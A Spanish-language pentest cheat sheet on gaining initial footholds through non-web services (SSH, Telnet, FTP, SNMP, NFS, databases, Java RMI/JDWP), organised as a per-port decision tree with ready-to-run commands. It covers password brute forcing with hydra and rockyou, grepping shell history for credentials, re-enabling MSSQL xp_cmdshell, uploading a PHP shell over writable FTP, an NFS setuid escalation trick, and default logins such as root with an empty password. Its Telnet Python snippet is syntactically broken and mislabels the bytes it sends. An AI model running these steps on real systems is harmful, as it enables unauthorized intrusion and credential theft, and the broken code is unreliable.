# ENTRY POINTS — Footholds iniciales no-web

## Árbol de decisión

```
¿Qué servicio expone el objetivo?
├─ 21 FTP → ¿login anónimo? → ¿writable? (sube payload/revisa .bashrc) → else hydra/proftpd vsftp mods
├─ 22 SSH → enumerar usuarios (nmap ssh-enum), auth bcrypt? → hydra + wordlist → key found? (id_rsa)
├─ 23 Telnet → RAMA TÉCNICA COMPLETA (ver abajo): negociación IAC + default creds incluida root/(vacío)
├─ 25 SMTP → user enum (VRFY/EXPN rcpt to:) → phishing simulado en lab? open relay?
├─ 53 DNS → zone transfer AXFR (`dig axfr @ns dominio`) → subdomains internos
├─ 69 TFTP → intentar downloads comunes (config.txt, firmware)
├─ 111 RPC → rpcinfo; NFS mount sin auth? (`showmount -e`)
├─ 161 SNMP → community strings: public/private → snmpwalk gigante → creds/rodas
├─ 139/445 SMB → módulo ad-network.md directamente
├─ 873 rsync → rsync anonymous listing? config readable? RCE vía módulos/rsyncd
├─ 1099/1010x Java RMI → beanshooter; JDWP (debug port) → RCE directo
├─ 1433/3306/5432 DBs → creds default (sa/sa, root/root) → SQL access = archivo/cmdshell (MSSQL `xp_cmdshell`, MySQL UDF/lib, PG pg_read_file→RCE COPY FROM PROGRAM)
├─ 3389 RDP → hydra + crowbar con users; BlueKeep si viejo
├─ 5900 VNC → 100ms timing attack para password ( >6 chars rompible ) 
└─ 27017 MongoDB → no-auth bind? metasploit mongodb login banner
```

## Comandos y trampas críticas

### SSH
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt <target> ssh -t 4      # throttling habitual
ssh-keyscan <target>                          # algoritmos → versión aproximada
# CVEs históricos: libssh auth bypass (<0.8.4? → ssh connect X "bye" bypasses)
# usuario válido + id_rsa sin passphrase → acceso directo; también chequea authorized_keys
find / -name authorized_keys 2>/dev/null     # desde otro foothold
grep -ri "password\|pass:\|pwd=" ~/.bash_history 2>/dev/null   # goldmine habitual
```
Trampas: comprobar `sudo -l` antes que el privesc local; y siempre probar la contraseña SSH contra otros servicios (mysql, grafana, web login, RDP...) — reuso cruzado R6.

### Telnet (rama endurecida tras auditoría real — caso Meow/HTB)

Comportamiento técnico del servicio que SIEMPRE aplica y rompe a los novatos:
- **Negociación IAC obligatoria**: el servidor manda `IAC DO` (TTYPE, NAWS, XDISPLOC, NEWENV) y muchos telnetd quedan MUDOS hasta responderlos. Un cliente raw de sockets fallará aquí.
- **Banner retardado**: puede tardar **~10 s** en aparecer el prompt. No dar por muerto el servicio por timeout corto.
- **Cooldown entre conexiones**: conecta demasiado rápido tras una sesión y el servicio devuelve 0 bytes; espera **~15–20 s** entre intentos. No es un falso positivo ni un firewall.
- **Host atacante Windows no tiene telnet.exe** por defecto: `dism /Online /Enable-Feature /FeatureName:TelnetClient`, o mejor cliente Python propio:
```python
import socket, time
def iac(c):
    s.sendall(b"\xff\xfc\x24"   # WILL TTYPE
              + b"\xff\xfb\x26\x\xff\xfb\x27")  # DON'T NAWS/DISPLAY... responder DO/WILL según pida
```
(o scripting en Windows: cliente propio `telnet_session.py` estilo HTB-lab que responde IAC + espera 10 s + cooldown 20 s entre sesiones).

Credenciales default probadas EN ORDEN (evidencia de campo en labs tipo Meow):
1. `root` / **(password vacío)** ← el gran olvidado; pruébalo PRIMERO en labs
2. `admin`/`admin`, `root`/`root`, `administrator`/blank
3. Username discovery previo: errores de login distintos revelan si el usuario existe ("Login incorrecto" vs "Login timed out").
Confirmación R2: `/etc/shadow` de la víctima (`root::18785:...` = sin password) valida el blank a nivel de sistema.

Trampas específicas Telnet documentadas en campo: PTS anti-falso-negativo (creer "no hay servicio" cuando solo falta IAC/cooldown) — es el negativo MÁS FRECUENTE de esta rama. Debug crudo con dump hex antes de declarar nada (R5).

### FTP anónimo
```bash
ftp <target>  # login: anonymous/passless; site commands?
quote SITE HELP                              # puede exponer SITE EXEC (ProFTPD mod_copy, WS_FTP)
# writable check: sube un archivo benigno. Si es un mirror de HTTP www-root: sube shell.php
```

### SNMP (un foothold enormemente infrautilizado)
```bash
snmpbulkwalk -c public -v2c <target> | head -200        # interfaces, rutas, vecinos
onesixtyone -c /usr/share/seclists/SNMP/community.txt <target>  # brute force communities privadas
snmpwalk -v2c -c public <target> hrSWRunPath             # software instalado (→ exploits de versión)
# MIBs de valor: sysDescr.0 (OS exacto), enterprises.* (Cisco configs, vecinos, rutas)
snmpwalk -v2c -c public <target> NET-SNMP-EXTEND-MIB::nsExtendObjects   # si hay "extend" definido → posible RCE
```

### NFS/RPC
```bash
rpcinfo -p <target>
showmount -e <target>              # exporta "/"? 
sudo mkdir -p /tmp/nfs && mount -t nfs <target>:/sharedfolder /tmp/nfs
# no_root_squash? monta como root local= remoto. File perms y SUID via UID mapping trick:
# compilar binario setuid+uid0 → subirlo montado localmente con permisos → ejecutar remoto.
```

### Bases de datos
```powershell
# MSSQL con credencial: verificar version → xp_cmdshell reenable (desde usuario sa):
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
# Impersonation path cuando NO eres sa pero tienes IMPERSONATE: ( Abuse: sa/IS_MEMBER )
sqlcmd -S <target> -U user -P pass -Q "SELECT IS_SRVROLEMEMBER('sysadmin')"
# links: SELECT * FROM sysservers → OPENQUERY hacia otras máquinas (pivot!)
# MySQL: UDF rce con libmysqludf si FILE privilege + secure_file_priv=""
```

### Java services (RMI/JDWP/Hessian/etc.)
```bash
# nmap scripts: rmi-dumpregistry
nuclei -u http://<target> -t technologies/ ; banner grabs a "JVM", "Hessian", "Java"
jdwp-shellifier.py --target <t> --port 8000    # debug port abierto (recon jdwp: nmap script jdwp-exec)
```

## Anti-falso-positivos y verificación mínima
- Credencial "válida": confirmar con sesión real interactiva o comando autenticado que retorna data del target (no confiar solo en exit code).
- Antes de proclamar "anonymous FTP allowed", confirmar listado NO-vacío (login válido ≠ nada accesible).

## Cadena recomendada típica
SNMP leak → credenciales/versión → SSH weak cred → acceso shell → privesc module → root.
